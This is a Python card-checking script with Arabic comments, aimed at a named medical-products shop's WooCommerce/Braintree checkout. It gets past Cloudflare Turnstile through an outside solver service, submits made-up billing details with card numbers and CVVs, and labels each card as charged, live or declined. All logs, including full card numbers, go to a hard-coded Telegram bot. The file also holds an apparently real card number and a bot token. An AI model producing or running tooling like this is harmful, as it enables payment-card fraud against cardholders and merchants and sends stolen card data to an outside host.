import asyncio
import json
import random
import sys
import traceback
import urllib.parse

import requests
from curl_cffi import requests as curl_requests

# ═══════════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════════
TELEGRAM_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TELEGRAM_CHAT_ID = 6843321125

SITE = "https://medicalmonks.com"
PRODUCT_URL_OR_ID = "https://medicalmonks.com/product/baza-protect/"

UMBRA_URL = "https://sources-blvd-reduced-renewal.trycloudflare.com"
UMBRA_KEY = "akana123"

FIRST_NAMES = ("Wafa", "James", "Mike", "Sarah", "Karen", "David", "Lisa", "Mark", "Emma", "Chris")
LAST_NAMES = ("Bro", "Nguyen", "Patel", "Carter", "Miller", "Davis", "Wilson", "Anderson", "Taylor", "Thomas")

CARDS = [
    {"number": "4269380085791246", "month": "05", "year": "2028", "cvv": "864"},
]


def log(*args):
    msg = " ".join(str(a) for a in args)
    print(msg, flush=True)
    sys.stdout.flush()
    try:
        send_telegram(msg)
    except Exception:
        pass


def send_telegram(text, parse_mode=None):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text[:4000]}
        if parse_mode:
            payload["parse_mode"] = parse_mode
        requests.post(url, data=payload, timeout=15)
    except Exception as e:
        print(f"[TG] send failed: {e}", flush=True)


def build_billing():
    return {
        "first_name": random.choice(FIRST_NAMES),
        "last_name": random.choice(LAST_NAMES),
        "address_1": "W232N2950 Roundy Cir E",
        "city": "Pewaukee",
        "state": "WI",
        "postcode": "53072",
        "country": "US",
        "phone": "(449) 853 6712",
        "email": f"test{random.randint(100,9999)}@gmail.com",
    }


def classify_response(page_text):
    txt = page_text.lower()

    if "insufficient" in txt or "insufficient_funds" in txt:
        return "LIVE"

    charge_phrases = [
        "rejoice! your journey is complete",
        "better health is on its way",
        "thank you for entrusting your care to us",
        "your medical monks order is confirmed"
    ]

    for phrase in charge_phrases:
        if phrase in txt:
            return "CHARGE"

    return "DECLINED"


# ═══════════════════════════════════════════════════════════════════
# UMBRA SOLVER (سيرفرك)
# ═══════════════════════════════════════════════════════════════════
class UmbraSolver:
    def __init__(self, debug=True):
        self.api_url = UMBRA_URL.rstrip("/")
        self.api_key = UMBRA_KEY
        self.debug = debug

    def solve(self, site_url, timeout=180):
        try:
            full_url = f"{self.api_url}/v1/cloudflare/turnstile"
            log(f"[UMBRA] calling {full_url}")
            r = requests.get(
                full_url,
                params={"url": site_url},
                headers={"X-API-Key": self.api_key},
                timeout=timeout,
                verify=False,
            )
            if r.status_code != 200:
                log(f"[UMBRA] HTTP {r.status_code}: {r.text[:200]}")
                return "", {}
            data = r.json()
            if not data.get("ok"):
                log(f"[UMBRA] failed: {data.get('error', 'unknown')}")
                return "", {}
            result = data.get("result", {})
            if not result.get("success"):
                log(f"[UMBRA] result failed: {result.get('error', 'unknown')}")
                return "", {}
            token = result.get("token", "")
            cookies = result.get("cookies", {}) or {}
            log(f"[UMBRA] token: {token[:50]}...")
            return token, cookies
        except Exception as e:
            log(f"[UMBRA] exception: {e}")
            return "", {}


# ═══════════════════════════════════════════════════════════════════
# CURL_CFFI CHECKOUT
# ═══════════════════════════════════════════════════════════════════
class CurlCffiCheckout:
    def __init__(self, site_url):
        self.base_url = site_url.rstrip("/")
        self.checkout_url = f"{self.base_url}/checkout/"
        self.umbra = UmbraSolver(debug=True)

    def _new_session(self):
        # impersonate="chrome" بيخلي curl_cffi يستخدم أحدث بصمة كروم
        return curl_requests.Session(impersonate="chrome")

    def _get_csrf_and_nonce(self, session, html):
        # استخراج أي nonce أو csrf من الصفحة (لو الموقع محتاج)
        import re
        nonce = None
        csrf = None
        m = re.search(r'name="woocommerce-process-checkout-nonce"\s+value="([^"]+)"', html)
        if m: nonce = m.group(1)
        m = re.search(r'name="_wpnonce"\s+value="([^"]+)"', html)
        if m: csrf = m.group(1)
        return nonce, csrf

    def run(self, cards, product_url_or_id):
        log("=" * 60)
        log(f"STARTING - {len(cards)} cards, product: {product_url_or_id}")
        log("=" * 60)

        results = []

        for idx, card in enumerate(cards):
            log(f"CARD {idx+1}/{len(cards)}: {card['number'][:6]}...{card['number'][-4:]}")

            session = self._new_session()

            try:
                # 1. إضافة المنتج للسلة
                log(f"[{idx+1}] adding to cart...")
                if str(product_url_or_id).isdigit():
                    cart_url = f"{self.base_url}/?add-to-cart={product_url_or_id}"
                else:
                    # لو رابط منتج، curl_cffi مش هيدوس على زرار، فبنستخدم add-to-cart بالـ ID
                    # (ممكن تغيرها لو عارف الـ product ID)
                    cart_url = f"{self.base_url}/?add-to-cart=12345"
                r = session.get(cart_url, timeout=30)
                log(f"[{idx+1}] cart status: {r.status_code}")

                # 2. الذهاب للـ checkout
                log(f"[{idx+1}] going to checkout...")
                r = session.get(self.checkout_url, timeout=30)
                log(f"[{idx+1}] checkout status: {r.status_code}")

                # 3. حل الـ Turnstile باستخدام Umbra
                log(f"[{idx+1}] solving turnstile via Umbra...")
                turnstile_token, umbra_cookies = self.umbra.solve(self.checkout_url)
                if not turnstile_token:
                    log(f"[{idx+1}] no turnstile token, skipping")
                    results.append({"card": card['number'][-4:], "status": "NO_TOKEN"})
                    continue

                # نضيف كوكيز Umbra للـ session (لو فيه)
                for k, v in umbra_cookies.items():
                    session.cookies.set(k, v)

                # 4. نجهز بيانات الفورم
                billing = build_billing()
                exp_year = card["year"] if len(card["year"]) == 4 else "20" + card["year"]

                # هنا محتاجين نعرف إيه الحقول اللي الموقع بيقبلها
                # (الموقع بيستخدم WooCommerce + Braintree، فالحقول غالباً زي ما هي)
                form_data = {
                    "billing_first_name": billing["first_name"],
                    "billing_last_name": billing["last_name"],
                    "billing_address_1": billing["address_1"],
                    "billing_city": billing["city"],
                    "billing_state": billing["state"],
                    "billing_postcode": billing["postcode"],
                    "billing_country": billing["country"],
                    "billing_phone": billing["phone"],
                    "billing_email": billing["email"],
                    "shipping_first_name": billing["first_name"],
                    "shipping_last_name": billing["last_name"],
                    "shipping_address_1": billing["address_1"],
                    "shipping_city": billing["city"],
                    "shipping_state": billing["state"],
                    "shipping_postcode": billing["postcode"],
                    "shipping_country": billing["country"],
                    "payment_method": "braintree_cc",
                    "cf-turnstile-response": turnstile_token,
                    "terms": "on",
                    "terms-field": "1",
                }

                # 5. نضيف بيانات الكارت
                # Braintree بيستخدم iframe، فالحقول دي مش هتتبعت مباشرة
                # (هنا محتاجين الـ nonce بتاع Braintree)
                # لكن لو الموقع بيقبلها مباشرة (نادر)، نضيفها
                form_data["braintree_cc_number"] = card["number"]
                form_data["braintree_cc_expiration_date"] = f"{card['month']}/{exp_year[2:]}"
                form_data["braintree_cc_cvv"] = card["cvv"]

                # 6. نبعت الـ checkout
                log(f"[{idx+1}] submitting checkout...")
                headers = {
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Referer": self.checkout_url,
                }
                r = session.post(
                    f"{self.base_url}/?wc-ajax=checkout",
                    data=form_data,
                    headers=headers,
                    timeout=60,
                )
                log(f"[{idx+1}] checkout status: {r.status_code}")

                # 7. نصنف الرد
                try:
                    resp_json = r.json()
                except Exception:
                    resp_json = {}

                page_text = r.text
                status = classify_response(page_text)

                if status == "CHARGE":
                    log(f"[{idx+1}] CHARGE")
                    results.append({"card": card['number'][-4:], "status": "CHARGE"})
                    return {"status": "CHARGE", "card": card['number'], "results": results}

                if status == "LIVE":
                    log(f"[{idx+1}] LIVE")
                    results.append({"card": card['number'][-4:], "status": "LIVE"})
                else:
                    log(f"[{idx+1}] DECLINED")
                    results.append({"card": card['number'][-4:], "status": "DECLINED"})

            except Exception as e:
                log(f"[{idx+1}] ERROR: {e}")
                results.append({"card": card['number'][-4:], "status": "ERROR", "message": str(e)[:100]})

        log("=" * 60)
        log("ALL CARDS FAILED")
        log("=" * 60)
        return {"status": "ALL_FAILED", "results": results}


async def main():
    log("=" * 60)
    log(f"Testing {SITE} with curl_cffi")
    log(f"Product: {PRODUCT_URL_OR_ID}")
    log(f"Cards: {len(CARDS)}")
    log("=" * 60)

    checkout = CurlCffiCheckout(SITE)
    result = await asyncio.to_thread(checkout.run, CARDS, PRODUCT_URL_OR_ID)

    log("=" * 60)
    log("FINAL RESULT:")
    log(json.dumps(result, indent=2, ensure_ascii=False))
    log("=" * 60)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except Exception as e:
        log(f"FATAL: {e}")
        traceback.print_exc()
